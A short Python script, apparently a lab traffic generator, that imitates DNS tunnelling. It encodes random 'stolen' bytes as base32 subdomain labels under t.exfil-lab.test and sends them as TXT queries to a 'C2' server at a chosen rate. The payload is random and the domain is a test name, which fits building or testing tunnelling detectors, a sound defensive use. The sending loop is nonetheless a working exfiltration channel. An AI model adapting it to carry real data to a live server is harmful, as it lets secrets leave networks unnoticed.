"""DNS tunnelling ("novel" attack): many unique long-subdomain TXT queries to a rogue resolver.

Each query encodes 'stolen' data as base32 labels under t.exfil-lab.test, sent from a fresh
UDP socket (new source port) like typical tunnelling tools. Usage: dns_tunnel.py C2 DURATION RATE
"""

import base64
import os
import random
import socket
import struct
import sys
import time

server, duration, rate = sys.argv[1], float(sys.argv[2]), float(sys.argv[3])


def query(name: str) -> bytes:
    header = struct.pack(">HHHHHH", random.randint(0, 0xFFFF), 0x0100, 1, 0, 0, 0)
    qname = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\x00"
    return header + qname + struct.pack(">HH", 16, 1)  # TXT, IN


deadline = time.time() + duration
n = 0
while time.time() < deadline:
    data = base64.b32encode(os.urandom(70)).decode().rstrip("=").lower()
    labels = [data[i : i + 60] for i in range(0, len(data), 60)]
    name = ".".join(labels + [f"s{n}", "t", "exfil-lab", "test"])
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.settimeout(1.0)
        s.sendto(query(name), (server, 53))
        try:
            s.recvfrom(4096)
        except OSError:
            pass
    n += 1
    time.sleep(1.0 / rate)
print(f"dns queries sent: {n}")
